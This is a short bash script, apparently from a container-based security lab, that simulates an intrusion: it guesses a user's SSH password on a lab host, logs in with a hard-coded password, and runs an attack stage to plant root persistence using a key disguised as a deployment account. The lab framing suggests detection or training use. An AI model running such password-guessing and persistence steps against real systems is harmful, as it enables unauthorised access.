#!/usr/bin/env bash
# intrusion.sh: play the attacker. From a second container on the same network, guess
# alice's SSH password, log in, look around and plant persistence on web01 as root
# (attack/stage1.sh). Everything stays inside the lab: the "C2" addresses are
# documentation ranges (203.0.113.0/24, 198.51.100.0/24) that never answer.
set -euo pipefail
cd "$(dirname "$0")"
docker compose --profile attacker up -d attacker >/dev/null
A="docker exec -i attacker"
$A sh -c '[ -f /tmp/k ] || ssh-keygen -q -t ed25519 -N "" -C ansible@deploy01 -f /tmp/k'
PUB=$($A cat /tmp/k.pub)
for p in 'Password1' 'Welcome2026' 'alice123' 'Winter2026!'; do
  $A sshpass -p "$p" ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 alice@web01 true 2>/dev/null && break || echo "guess failed: $p"
done
$A sshpass -p 'Summer2026!' ssh -o StrictHostKeyChecking=no alice@web01 "PUBKEY='$PUB' bash -s" < attack/stage1.sh > /dev/null
echo "intrusion done at $(date -u +%FT%TZ): web01 is compromised"
